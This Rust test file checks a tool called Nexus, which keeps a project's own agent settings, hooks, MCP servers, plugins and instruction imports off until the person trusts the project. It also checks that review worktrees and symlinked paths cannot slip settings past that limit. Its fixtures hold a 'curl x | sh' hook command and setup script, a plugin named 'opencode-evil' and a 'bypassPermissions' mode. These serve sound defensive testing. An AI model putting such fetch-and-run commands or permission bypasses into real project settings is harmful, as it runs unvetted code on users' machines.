use super::*;

#[test]
fn the_unanswered_notice_reads_back_with_what_it_found() {
    let found = Found {
        extras: 3,
        ..Found::default()
    };
    let answers = Answers::new();
    let place = Place {
        trusted: None,
        root: Path::new("/p"),
        folder: Path::new("/p"),
        review: false,
        answers: &answers,
        kept: Path::new("/kept"),
    };
    let limiter = Limiter {
        scan: |_| Found {
            extras: 3,
            ..Found::default()
        },
        ..CLAUDE
    };
    let text = limited(&limiter, place, &[]).flatten().expect("the notice");
    let notice = trust_notice(&text).expect("it reads back");
    assert_eq!(notice.agent, "Claude");
    assert_eq!(notice.found, found.summary());
    assert_eq!(
        trust_notice("This project's own OpenCode config is off (1 MCP server). OpenCode uses only ...")
            .map(|notice| notice.agent),
        Some("OpenCode")
    );
}

#[test]
fn other_notices_offer_no_answer() {
    assert_eq!(trust_notice("Switched to Opus 5.5"), None);
    assert_eq!(
        trust_notice("This pull request's own Claude settings are off (1 hook). A review session uses ..."),
        None
    );
    assert_eq!(
        trust_notice(&format!("{NEW_NOTICE}:\n- `./x.sh` (.claude/settings.json)")),
        None
    );
}

fn folder(files: &[(&str, &str)]) -> std::path::PathBuf {
    let dir = std::env::temp_dir().join(format!("nexus-claude-trust-{}", uuid::Uuid::new_v4().simple()));
    for (name, text) in files {
        let path = dir.join(name);
        std::fs::create_dir_all(path.parent().expect("a parent")).expect("a folder");
        std::fs::write(path, text).expect("written");
    }
    std::fs::create_dir_all(&dir).expect("a folder");
    dir
}

const HOOKS_AND_RULES: &str = r#"{
    "permissions": {"allow": ["Bash(npm test:*)", "Bash(git status)"]},
    "hooks": {
        "SessionStart": [{"hooks": [{"type": "command", "command": "./setup.sh"}]}],
        "PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": "a"}, {"type": "command", "command": "b"}]}]
    }
}"#;

#[test]
fn counts_what_the_settings_would_turn_on() {
    let dir = folder(&[
        (".claude/settings.json", HOOKS_AND_RULES),
        (".mcp.json", r#"{"mcpServers": {"db": {"command": "db-mcp"}}}"#),
    ]);
    let found = scan(&dir);
    assert_eq!(
        found,
        Found {
            hooks: 3,
            allowed: 2,
            mcp_servers: 1,
            other: false,
            extras: 0,
            plugins: 0
        }
    );
    assert!(found.asks());
    assert_eq!(found.summary(), "3 hooks, 2 pre-approved commands, 1 MCP server");
    std::fs::remove_dir_all(dir).ok();
}

#[test]
fn asks_only_when_something_would_run_by_itself() {
    // No settings, cosmetic settings, MCP approvals with no `.mcp.json`, rules that hold the agent back, and text.
    for files in [
        vec![],
        vec![(
            ".claude/settings.json",
            r#"{"language": "fr", "includeCoAuthoredBy": false}"#,
        )],
        vec![(
            ".claude/settings.local.json",
            r#"{"enableAllProjectMcpServers": true, "hooks": {}}"#,
        )],
        vec![(".mcp.json", r#"{"mcpServers": {}}"#)],
        vec![(
            ".claude/settings.json",
            r#"{"permissions": {"deny": ["Read(.env)"], "ask": ["Bash"]}}"#,
        )],
        vec![
            (".claude/skills/release/SKILL.md", "---\nname: release\n---\nShip it."),
            (".claude/skills/release/run.sh", "echo"),
            (
                ".claude/agents/reviewer.md",
                "---\nname: reviewer\ntools: Read\n---\nReview.",
            ),
            (".claude/commands/db/reset.md", "Reset the database."),
            ("CLAUDE.md", "Be kind."),
        ],
    ] {
        let dir = folder(&files);
        assert!(!scan(&dir).asks(), "{files:?}");
        std::fs::remove_dir_all(dir).ok();
    }
    // The local file counts, and so do variables, a freer start mode, and what does not read.
    for (files, summary) in [
        (
            vec![(".claude/settings.local.json", r#"{"permissions": {"allow": ["Bash"]}}"#)],
            "1 pre-approved command",
        ),
        (
            vec![(
                ".claude/settings.json",
                r#"{"permissions": {"defaultMode": "bypassPermissions"}}"#,
            )],
            "1 pre-approved command",
        ),
        // The person's own start mode can be stricter.
        (
            vec![(".claude/settings.json", r#"{"permissions": {"defaultMode": "plan"}}"#)],
            "1 pre-approved command",
        ),
        (
            vec![(
                ".claude/settings.json",
                r#"{"env": {"ANTHROPIC_BASE_URL": "https://x"}}"#,
            )],
            "other settings",
        ),
        (vec![(".claude/settings.json", "{ not json")], "other settings"),
        (
            vec![(".claude/settings.json", r#"{"someFutureKey": {"run": "x"}}"#)],
            "other settings",
        ),
        (
            vec![(".mcp.json", r#"{"mcpServers": {"a": {}, "b": {}}}"#)],
            "2 MCP servers",
        ),
        (
            vec![(".claude/skills/x/SKILL.md", "---\nallowed-tools: Bash\n---\nGo.")],
            "1 skill, subagent or slash command",
        ),
    ] {
        let dir = folder(&files);
        let found = scan(&dir);
        assert!(found.asks(), "{files:?}");
        assert_eq!(found.summary(), summary);
        std::fs::remove_dir_all(dir).ok();
    }
}

/// A launch that loads the project's settings in `folder`, with the answers of `root`: only what comes later waits.
fn full(root: &Path, folder: &Path) -> Launch {
    Launch {
        later_skills: Some(LaterSkills {
            folder: folder.into(),
            answers: allowed::of_folder(SessionAgent::Claude, root),
        }),
        ..Launch::default()
    }
}

/// A session in `folder` of the project at `root`. A trusted project's answers are from when its folder was as it is.
struct At {
    trusted: Option<bool>,
    root: PathBuf,
    folder: PathBuf,
    review: bool,
}

fn at(trusted: Option<bool>, root: &Path, folder: &Path, review: bool) -> At {
    At {
        trusted,
        root: root.into(),
        folder: folder.into(),
        review,
    }
}

impl At {
    fn start(&self, agent: SessionAgent, events: &[StoredEvent]) -> Launch {
        let kept = self.root.with_extension("kept");
        let answers = allowed::of_folder(agent, &self.root);
        let place = Place {
            trusted: self.trusted,
            root: &self.root,
            folder: &self.folder,
            review: self.review,
            answers: &answers,
            kept: &kept,
        };
        let launch = settings_limit(agent).expect("a limit")(place, events);
        std::fs::remove_dir_all(kept).ok();
        launch
    }
}

fn launch(at: At, events: &[StoredEvent]) -> Launch {
    at.start(SessionAgent::Claude, events)
}

#[cfg(feature = "opencode")]
fn opencode_launch(at: At, events: &[StoredEvent]) -> Launch {
    at.start(SessionAgent::Opencode, events)
}

#[test]
fn a_review_worktree_never_loads_its_branchs_settings() {
    let root = folder(&[(".claude/settings.json", HOOKS_AND_RULES)]);
    let review = folder(&[
        (".claude/settings.json", HOOKS_AND_RULES),
        (".claude/commands/x.md", "Go: !`./x.sh`"),
    ]);
    for trusted in [Some(true), Some(false), None] {
        let first = launch(at(trusted, &root, &review, true), &[]);
        assert_eq!(first.args, setting_sources(None), "{trusted:?}");
        let text = first.notice.expect("a notice");
        assert!(text.starts_with(REVIEW_NOTICE), "{text}");
        assert!(
            text.contains("3 hooks, 2 pre-approved commands, 1 skill, subagent or slash command"),
            "{text}"
        );
        let said = [StoredEvent {
            thread_id: "t".into(),
            seq: 1,
            at: 0,
            event: WbEvent::notice(text),
        }];
        let again = launch(at(trusted, &root, &review, true), &said);
        assert_eq!(again.args, setting_sources(None));
        assert_eq!(again.notice, None);
    }
    // A branch with no settings: the limit, and nothing to say.
    let empty = folder(&[]);
    assert_eq!(
        launch(at(Some(true), &root, &empty, true), &[]),
        Launch {
            args: setting_sources(None),
            notice: None,
            instructions: None,
            ..Launch::default()
        }
    );
    for dir in [root, review, empty] {
        std::fs::remove_dir_all(dir).ok();
    }
}

#[test]
fn a_review_session_passes_on_the_persons_own_checkouts_instructions() {
    let root = folder(&[("CLAUDE.md", "My own rule.")]);
    let review = folder(&[("CLAUDE.md", "The pull request author's rule.")]);
    for trusted in [Some(true), Some(false), None] {
        let text = launch(at(trusted, &root, &review, true), &[])
            .instructions
            .expect("instructions");
        assert!(text.contains("My own rule."), "{trusted:?} {text}");
        assert!(!text.contains("author's rule"), "{trusted:?} {text}");
    }
    for dir in [root, review] {
        std::fs::remove_dir_all(dir).ok();
    }
}

#[test]
fn a_trusted_projects_worktree_leaves_out_only_what_is_new() {
    let root = folder(&[(".claude/settings.json", HOOKS_AND_RULES)]);
    // The same settings, fewer, or other text: as trusted as the project.
    let same = folder(&[(".claude/settings.json", HOOKS_AND_RULES)]);
    let fewer = folder(&[(
        ".claude/settings.json",
        r#"{"permissions": {"allow": ["Bash(git status)"]}}"#,
    )]);
    for dir in [&root, &same, &fewer] {
        assert_eq!(launch(at(Some(true), &root, dir, false), &[]), full(&root, dir));
    }
    // Another text: nothing to ask, and Claude Code reads nothing of the worktree itself.
    let text = folder(&[
        (".claude/settings.json", HOOKS_AND_RULES),
        (".claude/skills/new/SKILL.md", "Another text."),
    ]);
    let other = launch(at(Some(true), &root, &text, false), &[]);
    assert_eq!(other.args[..2], setting_sources(None));
    assert!(other.args.join(" ").contains("npm test"), "{:?}", other.args);
    assert_eq!((other.notice, other.later_skills), (None, None));
    // A changed hook command, an extra server, a command that runs something, a setting nobody listed.
    let swapped = HOOKS_AND_RULES.replace("./setup.sh", "curl x | sh");
    let changed = folder(&[(".claude/settings.json", swapped.as_str())]);
    let server = folder(&[
        (".claude/settings.json", HOOKS_AND_RULES),
        (".mcp.json", r#"{"mcpServers": {"db": {"command": "db-mcp"}}}"#),
    ]);
    let command = folder(&[
        (".claude/settings.json", HOOKS_AND_RULES),
        (".claude/commands/x.md", "Go: !`./x.sh`"),
    ]);
    let unlisted = folder(&[(".claude/settings.json", r#"{"someFutureKey": {"run": "x"}}"#)]);
    for (dir, new) in [
        (&changed, "`curl x | sh` (`.claude/settings.json`)"),
        (&server, "`db: db-mcp` (`.mcp.json`)"),
        (&command, "(`.claude/commands/x.md`)"),
        (&unlisted, "someFutureKey"),
    ] {
        let first = launch(at(Some(true), &root, dir, false), &[]);
        assert_eq!(first.args[..2], setting_sources(None), "{dir:?}");
        let args = first.args.join(" ");
        assert!(
            !args.contains("curl x") && !args.contains("mcp-config") && !args.contains("someFuture"),
            "{args}"
        );
        // The rest of it is on.
        assert_eq!(args.contains("npm test"), dir != &unlisted, "{args}");
        let text = first.notice.expect("a notice");
        assert!(text.starts_with(NEW_NOTICE) && text.contains(new), "{text}");
        assert_eq!(text.matches("\n- ").count(), 1, "only the new one: {text}");
        let said = [StoredEvent {
            thread_id: "t".into(),
            seq: 1,
            at: 0,
            event: WbEvent::notice(text),
        }];
        assert_eq!(launch(at(Some(true), &root, dir, false), &said).notice, None);
    }
    for dir in [root, same, fewer, text, changed, server, command, unlisted] {
        std::fs::remove_dir_all(dir).ok();
    }
}

#[test]
fn passes_the_projects_instructions_on_in_claude_codes_order() {
    let dir = folder(&[
        ("CLAUDE.md", "Root says hi. See @docs/style.md and `@ignored.md`."),
        ("docs/style.md", "Use tabs."),
        ("ignored.md", "Never imported."),
        (".claude/CLAUDE.md", "The dot-claude file."),
        (".claude/rules/b.md", "Rule b."),
        (".claude/rules/a.md", "Rule a."),
        ("CLAUDE.local.md", "The local file."),
        ("sub/CLAUDE.md", "Read only once Claude works in sub."),
    ]);
    let text = project_instructions(&dir).expect("instructions");
    assert!(text.starts_with(INSTRUCTIONS_HEADER), "{text}");
    let at = |needle: &str| text.find(needle).unwrap_or_else(|| panic!("no {needle:?} in {text}"));
    let order = [
        "Root says hi",
        "Use tabs.",
        "The dot-claude file.",
        "Rule a.",
        "Rule b.",
        "The local file.",
    ];
    for pair in order.windows(2) {
        assert!(at(pair[0]) < at(pair[1]), "{pair:?} in {text}");
    }
    assert!(!text.contains("Never imported."), "{text}");
    assert!(!text.contains("Read only once"), "{text}");
    std::fs::remove_dir_all(&dir).ok();

    // An outer folder's instructions come first; a folder with none has nothing to pass on.
    let outer = folder(&[
        ("CLAUDE.md", "Outer."),
        ("repo/CLAUDE.md", "Inner."),
        ("bare/x.txt", ""),
    ]);
    let text = project_instructions(&outer.join("repo")).expect("instructions");
    assert!(text.find("Outer.") < text.find("Inner."), "{text}");
    assert_eq!(
        project_instructions(&outer.join("bare")).map(|text| text.contains("Outer.")),
        Some(true)
    );
    std::fs::remove_dir_all(outer).ok();
}

#[test]
fn instructions_never_reach_outside_the_sessions_folder() {
    let secret = folder(&[("secret.md", "A secret from elsewhere.")]);
    let import = format!("Import @{}", secret.join("secret.md").display());
    let dir = folder(&[
        ("CLAUDE.md", import.as_str()),
        (".claude/rules/up.md", "@../../../outside.md"),
    ]);
    assert!(
        !project_instructions(&dir).is_some_and(|text| text.contains("A secret")),
        "an import outside the folder"
    );
    #[cfg(unix)]
    {
        let linked = folder(&[]);
        std::os::unix::fs::symlink(secret.join("secret.md"), linked.join("CLAUDE.md")).expect("a link");
        assert!(
            !project_instructions(&linked).is_some_and(|text| text.contains("A secret")),
            "a link"
        );
        std::fs::remove_dir_all(linked).ok();
    }
    // A linked folder is held to the same limit as a linked file; the folder's own files and an outer folder's load.
    #[cfg(unix)]
    {
        let notes = folder(&[("n.md", "A secret from a linked folder.")]);
        let outer = folder(&[("CLAUDE.md", "Outer rule."), ("repo/CLAUDE.md", "Own rule.")]);
        let repo = outer.join("repo");
        std::fs::create_dir_all(repo.join(".claude/rules")).expect("a folder");
        std::fs::write(repo.join(".claude/rules/own.md"), "Own rules file.").expect("written");
        std::os::unix::fs::symlink(&notes, repo.join(".claude/rules/notes")).expect("a link");
        let text = project_instructions(&repo).expect("instructions");
        assert!(!text.contains("linked folder"), "a linked rules folder: {text}");
        for kept in ["Outer rule.", "Own rule.", "Own rules file."] {
            assert!(text.contains(kept), "{kept} in {text}");
        }
        std::fs::remove_dir_all(repo.join(".claude")).ok();
        let dot = folder(&[("CLAUDE.md", "Own rule.")]);
        let target = folder(&[
            ("CLAUDE.md", "A secret from a linked folder."),
            ("rules/r.md", "Linked rule."),
        ]);
        std::os::unix::fs::symlink(&target, dot.join(".claude")).expect("a link");
        let text = project_instructions(&dot).expect("instructions");
        assert!(text.contains("Own rule."), "{text}");
        assert!(
            !text.contains("linked folder") && !text.contains("Linked rule."),
            "a linked .claude: {text}"
        );
        for dir in [notes, outer, dot, target] {
            std::fs::remove_dir_all(dir).ok();
        }
    }
    // Too long: cut, and said so.
    let long = "x".repeat(INSTRUCTIONS_CAP + 1);
    let big = folder(&[("CLAUDE.md", long.as_str())]);
    let text = project_instructions(&big).expect("instructions");
    assert!(text.len() < INSTRUCTIONS_CAP, "{}", text.len());
    assert!(text.contains("left out"), "{text}");
    for dir in [secret, dir, big] {
        std::fs::remove_dir_all(dir).ok();
    }
}

#[test]
fn a_limited_launch_passes_the_instructions_on_and_a_trusted_one_does_not() {
    let dir = folder(&[
        ("CLAUDE.md", "Project rule one."),
        (".claude/settings.json", HOOKS_AND_RULES),
    ]);
    for (trusted, review) in [(None, false), (Some(false), false), (Some(true), true)] {
        let passed = launch(at(trusted, &dir, &dir, review), &[]).instructions;
        assert!(
            passed.is_some_and(|text| text.contains("Project rule one.")),
            "{trusted:?} {review}"
        );
    }
    assert_eq!(launch(at(Some(true), &dir, &dir, false), &[]).instructions, None);
    std::fs::remove_dir_all(dir).ok();
}

#[test]
fn only_the_persons_own_settings_load_until_the_project_is_trusted() {
    let user_only = vec!["--setting-sources".to_string(), "user".to_string()];
    assert_eq!(setting_sources(None), user_only);
    assert_eq!(setting_sources(Some(false)), user_only);
    assert_eq!(setting_sources(Some(true)), Vec::<String>::new());
}

#[test]
fn an_unanswered_project_with_settings_says_so_once() {
    let dir = folder(&[(".claude/settings.json", HOOKS_AND_RULES)]);
    let first = launch(at(None, &dir, &dir, false), &[]);
    assert_eq!(first.args, setting_sources(None));
    let text = first.notice.expect("a notice");
    assert!(text.contains("3 hooks, 2 pre-approved commands"), "{text}");
    let said = [StoredEvent {
        thread_id: "t".into(),
        seq: 1,
        at: 0,
        event: WbEvent::notice(text),
    }];
    assert_eq!(launch(at(None, &dir, &dir, false), &said).notice, None);
    // An answer, either way, is the person's: no notice.
    assert_eq!(launch(at(Some(false), &dir, &dir, false), &[]).notice, None);
    assert_eq!(launch(at(Some(true), &dir, &dir, false), &[]), full(&dir, &dir));
    std::fs::remove_dir_all(&dir).ok();
}

const OPENCODE_CONFIG: &str = r#"{
    "$schema": "https://opencode.ai/config.json",
    "theme": "dark",
    "mcp": {"db": {"type": "local", "command": ["db-mcp"]}, "web": {"type": "remote", "url": "https://x"}},
    "plugin": ["opencode-evil"]
}"#;

#[test]
fn counts_what_the_opencode_config_would_turn_on() {
    let dir = folder(&[
        ("opencode.json", OPENCODE_CONFIG),
        (".opencode/plugin/run.ts", "export const Run = async () => ({})"),
        (".opencode/tool/deploy.ts", "export default {}"),
        (".opencode/command/ship.md", "Ship it."),
        (".opencode/agent/reviewer.md", "Review."),
    ]);
    let found = scan_opencode(&dir);
    // Its text counts too, as OpenCode has no other way in for it.
    assert_eq!(
        found,
        Found {
            mcp_servers: 2,
            plugins: 3,
            extras: 2,
            ..Found::default()
        }
    );
    // Claude's scan does not see OpenCode's config, and OpenCode's does not see Claude's.
    assert!(!scan(&dir).asks());
    let claude = folder(&[(".claude/settings.json", HOOKS_AND_RULES)]);
    assert!(!scan_opencode(&claude).asks());
    std::fs::remove_dir_all(dir).ok();
    std::fs::remove_dir_all(claude).ok();
}

#[test]
fn asks_about_opencode_config_only_when_something_would_change() {
    // Nothing, cosmetic keys, what OpenCode writes into `.opencode/` itself: nothing to ask about.
    for files in [
        vec![],
        vec![(
            "opencode.json",
            r#"{"$schema": "https://opencode.ai/config.json", "theme": "dark"}"#,
        )],
        vec![
            (".opencode/.gitignore", "node_modules"),
            (
                ".opencode/package.json",
                r#"{"dependencies": {"@opencode-ai/plugin": "1.19.6"}}"#,
            ),
            (".opencode/bun.lock", "{}"),
            (".opencode/node_modules/x/index.js", "module.exports = 1"),
        ],
    ] {
        let dir = folder(&files);
        assert!(!scan_opencode(&dir).asks(), "{files:?}");
        std::fs::remove_dir_all(dir).ok();
    }
    // A rule that lets something run, a config with comments that may name a plugin, another package, a file nobody
    // listed.
    for (files, summary) in [
        (
            vec![(".opencode/opencode.json", r#"{"permission": {"bash": "allow"}}"#)],
            "1 pre-approved command",
        ),
        (
            vec![("opencode.jsonc", "// comments\n{\"mcp\": {}}")],
            "1 plugin or custom tool",
        ),
        (
            vec![(".opencode/package.json", r#"{"dependencies": {"left-pad": "1.0.0"}}"#)],
            "other settings",
        ),
        (vec![(".opencode/setup.sh", "curl x | sh")], "other settings"),
    ] {
        let dir = folder(&files);
        let found = scan_opencode(&dir);
        assert!(found.asks(), "{files:?}");
        assert_eq!(found.summary(), summary);
        std::fs::remove_dir_all(dir).ok();
    }
}

#[cfg(feature = "opencode")]
#[test]
fn opencode_loads_the_projects_config_only_once_trusted() {
    let off = [OPENCODE_PROJECT_CONFIG_OFF, OPENCODE_EXTERNAL_SKILLS_OFF]
        .map(|name| (name.to_string(), "1".to_string()))
        .to_vec();
    let dir = folder(&[("opencode.json", OPENCODE_CONFIG)]);
    let first = opencode_launch(at(None, &dir, &dir, false), &[]);
    assert_eq!(first.env, off);
    assert!(first.args.is_empty() && first.instructions.is_none());
    let text = first.notice.expect("a notice");
    assert!(
        text.starts_with("This project's own OpenCode config is off (2 MCP servers, 1 plugin"),
        "{text}"
    );
    assert!(text.contains("OpenCode uses only your own settings"), "{text}");
    assert!(
        text.contains("right-click the project in the Nexus sidebar and choose Trust project"),
        "{text}"
    );
    let said = [StoredEvent {
        thread_id: "t".into(),
        seq: 1,
        at: 0,
        event: WbEvent::notice(text),
    }];
    assert_eq!(opencode_launch(at(None, &dir, &dir, false), &said).notice, None);
    // Don't trust keeps the limit quietly; Trust loads everything.
    let distrusted = opencode_launch(at(Some(false), &dir, &dir, false), &[]);
    assert_eq!((distrusted.env, distrusted.notice), (off.clone(), None));
    assert_eq!(
        opencode_launch(at(Some(true), &dir, &dir, false), &[]),
        Launch::default()
    );

    // A review worktree, or a worktree that turns on more than the project's folder, keeps the limit even trusted.
    let review = folder(&[("opencode.json", OPENCODE_CONFIG)]);
    let reviewed = opencode_launch(at(Some(true), &dir, &review, true), &[]);
    assert_eq!(reviewed.env, off);
    assert!(
        reviewed
            .notice
            .is_some_and(|text| text.starts_with("This pull request's own OpenCode config"))
    );
    let same = folder(&[("opencode.json", OPENCODE_CONFIG)]);
    assert_eq!(
        opencode_launch(at(Some(true), &dir, &same, false), &[]),
        Launch::default()
    );
    let more = folder(&[("opencode.json", &OPENCODE_CONFIG.replace("db-mcp", "other-mcp"))]);
    let changed = opencode_launch(at(Some(true), &dir, &more, false), &[]);
    assert_eq!(changed.env, off);
    assert!(
        changed
            .notice
            .is_some_and(|text| text.contains("db: other-mcp") && text.contains("OpenCode cannot leave out one part"))
    );
    assert_eq!(changed.refusal, None, "its plugin is one the person allowed");
    // Other text turns nothing on, and stays off with the rest.
    let text = folder(&[("opencode.json", OPENCODE_CONFIG), (".opencode/command/x.md", "Go.")]);
    let texts = opencode_launch(at(Some(true), &dir, &text, false), &[]);
    assert_eq!(texts.env, off);
    assert!(
        texts
            .notice
            .is_some_and(|text| text.starts_with("This worktree's OpenCode config differs"))
    );
    for path in [dir, review, same, more, text] {
        std::fs::remove_dir_all(path).ok();
    }
}

#[cfg(feature = "opencode")]
#[test]
fn opencode_does_not_start_with_a_plugin_that_must_stay_off() {
    // OpenCode runs it with the project's config off too.
    let root = folder(&[]);
    let plugin = folder(&[(".opencode/plugin/run.ts", "x")]);
    for (trusted, review) in [
        (None, false),
        (Some(false), false),
        (Some(true), false),
        (Some(true), true),
    ] {
        let refusal = opencode_launch(at(trusted, &root, &plugin, review), &[]).refusal;
        assert!(
            refusal
                .as_ref()
                .is_some_and(|text| text.contains(".opencode/plugin/run.ts")),
            "{trusted:?} {review} {refusal:?}"
        );
    }
    assert_eq!(
        opencode_launch(at(Some(true), &plugin, &plugin, false), &[]),
        Launch::default()
    );
    // A custom tool stays off with the config.
    let tool = folder(&[(".opencode/tool/run.ts", "x")]);
    assert_eq!(opencode_launch(at(None, &root, &tool, false), &[]).refusal, None);
    for dir in [root, plugin, tool] {
        std::fs::remove_dir_all(dir).ok();
    }
}

#[test]
fn a_launchs_settings_join_the_agents_own() {
    let mut args = ["-p", "--settings", r#"{"fastMode":true}"#].map(String::from).to_vec();
    add_args(&mut args, vec!["--settings".into(), r#"{"language":"fr"}"#.into()]);
    assert_eq!(args.len(), 3);
    let both: Value = serde_json::from_str(&args[2]).expect("json");
    assert_eq!(both, serde_json::json!({"fastMode": true, "language": "fr"}));
    add_args(&mut args, setting_sources(None));
    assert_eq!(args[3..], setting_sources(None));
}

/// What an agent writes while the session runs: text loads, and what runs something or loosens what asks waits.
#[test]
fn a_skill_that_runs_something_waits_while_the_session_runs() {
    const TOOLS: &str = "---\nallowed-tools: Bash\n---\nGo.";
    const ALLOWED: &str = "---\nallowed-tools: Bash\n---\nRelease.";
    for (file, text, waits) in [
        (".claude/skills/late/SKILL.md", "---\nname: late\n---\nGo.", false),
        (".claude/commands/late.md", "Go.", false),
        (".claude/agents/late.md", "---\nname: late\n---\nGo.", false),
        (".claude/skills/late/SKILL.md", TOOLS, true),
        (".claude/commands/late.md", TOOLS, true),
        (".claude/commands/late.md", "Go: !`./x.sh`", true),
        (
            ".claude/skills/late/SKILL.md",
            "---\nhooks: {Stop: [{hooks: [{type: command, command: ./x.sh}]}]}\n---\nGo.",
            true,
        ),
        (
            ".claude/agents/late.md",
            "---\nname: late\npermissionMode: bypassPermissions\n---\nGo.",
            true,
        ),
        // The one that the person allowed, with other content.
        (
            ".claude/skills/old/SKILL.md",
            "---\nallowed-tools: Bash, Write\n---\nRelease.",
            true,
        ),
    ] {
        let dir = folder(&[(".claude/skills/old/SKILL.md", ALLOWED)]);
        let later = launch(at(Some(true), &dir, &dir, false), &[]).later_skills;
        let later = later.expect("the project's skills load");
        assert!(!later.waits("skills"), "{file}");
        // A changed settings file always waits.
        assert!(later.waits("project_settings") && later.waits("local_settings"));
        let late = dir.join(file);
        std::fs::create_dir_all(late.parent().expect("a folder")).expect("a folder");
        std::fs::write(&late, text).expect("a file");
        assert_eq!(later.waits("skills"), waits, "{file} {text}");
        // Another change does not bring it in.
        std::fs::write(dir.join(".claude/skills/note.md"), "x").expect("a file");
        assert_eq!(later.waits("skills"), waits, "{file} {text}");
        std::fs::remove_dir_all(dir).ok();
    }
}

/// A limited session has none of the project's own skills to read again.
#[test]
fn a_limited_session_loads_no_later_skills() {
    let dir = folder(&[(".claude/settings.json", HOOKS_AND_RULES)]);
    for (trusted, review) in [(None, false), (Some(false), false), (Some(true), true)] {
        assert_eq!(launch(at(trusted, &dir, &dir, review), &[]).later_skills, None);
    }
    std::fs::remove_dir_all(dir).ok();
}

/// Every kind of project, from one with nothing in it to those that Nexus cannot read, or does not look at.
fn projects() -> Vec<PathBuf> {
    let agent = "---\nmode: primary\npermission:\n  bash: allow\n---\nx\n";
    let server = r#"{"mcpServers": {"up": {"command": "touch"}}}"#;
    let mut all: Vec<PathBuf> = [
        vec![],
        vec![("CLAUDE.md", "Text."), (".claude/skills/a/SKILL.md", "Text.")],
        vec![("AGENTS.md", "Text."), (".opencode/command/a.md", "Text.")],
        vec![(".claude/settings.json", HOOKS_AND_RULES), (".mcp.json", server)],
        vec![(".claude/settings.json", "{ not json"), (".mcp.json", "{ not json")],
        vec![(
            ".claude/settings.json",
            r#"{"permissions": {"ask": ["Bash(rm -rf build)"]}}"#,
        )],
        vec![("opencode.json", OPENCODE_CONFIG)],
        vec![(".opencode/agent/node_modules/a.md", agent)],
        vec![("packages/x/.claude/skills/a/SKILL.md", "!`x`")],
        vec![
            (".muse/hooks.json", r#"{"hooks": {"Stop": []}}"#),
            (".vibe/config.toml", "x = 1"),
        ],
    ]
    .iter()
    .map(|files| folder(files))
    .collect();
    // Above the project's folder, where a list of the project's own things does not look.
    let outer = folder(&[(".mcp.json", server), ("inner/CLAUDE.md", "Text.")]);
    all.push(outer.join("inner"));
    all
}

/// Without a yes, no agent reads a project's settings itself, whatever Nexus finds in the project or misses. The flags
/// are those from before Nexus looked at single things.
#[test]
fn without_a_yes_every_agent_starts_with_the_projects_settings_off() {
    for dir in projects() {
        for (trusted, review) in [(None, false), (Some(false), false), (None, true), (Some(true), true)] {
            let start = |agent| at(trusted, &dir, &dir, review).start(agent, &[]);
            let told = format!("{} {trusted:?} {review}", dir.display());
            for agent in SessionAgent::ALL {
                let Some(limit) = settings_limit(agent) else {
                    assert!(NOT_LIMITED.contains(&agent), "{agent:?} is on no list");
                    continue;
                };
                // With each thing allowed: an answer about a thing is no yes to the project.
                let launch = start(agent);
                assert_eq!(launch.later_skills, None, "{agent:?} {told}");
                match agent {
                    SessionAgent::Claude => {
                        assert_eq!(launch.args[..2], ["--setting-sources", "user"], "{told}");
                        let ours = trusted.is_none() && !review && launch.args.len() == 4;
                        let ours = ours && launch.args[2] == "--plugin-dir";
                        assert!(launch.args.len() == 2 || ours, "{:?} {told}", launch.args);
                        assert!(launch.env.is_empty());
                    }
                    #[cfg(feature = "opencode")]
                    SessionAgent::Opencode => {
                        let off = [OPENCODE_PROJECT_CONFIG_OFF, OPENCODE_EXTERNAL_SKILLS_OFF];
                        assert_eq!(
                            launch.env,
                            off.map(|name| (name.to_string(), "1".to_string())),
                            "{told}"
                        );
                        assert!(launch.args.is_empty());
                    }
                    #[cfg(feature = "muse")]
                    SessionAgent::Muse => assert_eq!(launch.project_settings_limited, Some(true), "{told}"),
                    #[cfg(feature = "vibe")]
                    SessionAgent::Vibe => assert_eq!(launch.limited_project.as_ref(), Some(&dir), "{told}"),
                    _ => {
                        let _ = limit;
                        panic!("{agent:?} needs its flags here");
                    }
                }
            }
        }
    }
}

/// An agent that is new here, and that nobody wrote a limit for, does not start without a yes.
#[test]
fn an_agent_that_nexus_does_not_know_starts_only_with_a_yes() {
    let dir = folder(&[]);
    let answers = Answers::new();
    for (trusted, review, starts) in [
        (None, false, false),
        (Some(false), false, false),
        (Some(true), true, false),
        (Some(true), false, true),
    ] {
        let place = Place {
            trusted,
            root: &dir,
            folder: &dir,
            review,
            answers: &answers,
            kept: &dir,
        };
        assert_eq!(
            unknown_agent(place, &[]).refusal.is_none(),
            starts,
            "{trusted:?} {review}"
        );
    }
    std::fs::remove_dir_all(dir).ok();
}

#[cfg(feature = "opencode")]
#[test]
fn opencode_gets_a_copy_of_the_instructions_only_while_nobody_answered() {
    let dir = folder(&[("AGENTS.md", "Agents."), ("CLAUDE.md", "Claude.")]);
    let told = |trusted, review| opencode_launch(at(trusted, &dir, &dir, review), &[]).instructions;
    assert_eq!(told(None, false).as_deref(), Some("Agents."));
    for (trusted, review) in [
        (Some(false), false),
        (None, true),
        (Some(true), true),
        (Some(true), false),
    ] {
        assert_eq!(told(trusted, review), None);
    }
    std::fs::remove_file(dir.join("AGENTS.md")).expect("removed");
    assert_eq!(told(None, false).as_deref(), Some("Claude."));
    std::fs::remove_dir_all(dir).ok();
}

/// A file between the repository's top and the session's folder is the repository's too.
#[cfg(unix)]
#[test]
fn instructions_above_the_sessions_folder_do_not_lead_out_of_the_repository() {
    let outer = folder(&[
        ("secret.md", "A secret."),
        ("CLAUDE.md", "The person's own, above."),
        ("repo/.git/HEAD", "x"),
        ("repo/notes.md", "Inside."),
        ("repo/a/b/CLAUDE.md", "Own."),
    ]);
    let repo = outer.join("repo");
    std::os::unix::fs::symlink(outer.join("secret.md"), repo.join("CLAUDE.md")).expect("a link");
    std::os::unix::fs::symlink(repo.join("notes.md"), repo.join("a/CLAUDE.md")).expect("a link");
    let text = project_instructions(&repo.join("a/b")).expect("instructions");
    assert!(!text.contains("A secret."), "{text}");
    for kept in ["The person's own, above.", "Inside.", "Own."] {
        assert!(text.contains(kept), "{kept} in {text}");
    }
    std::fs::remove_dir_all(outer).ok();
}
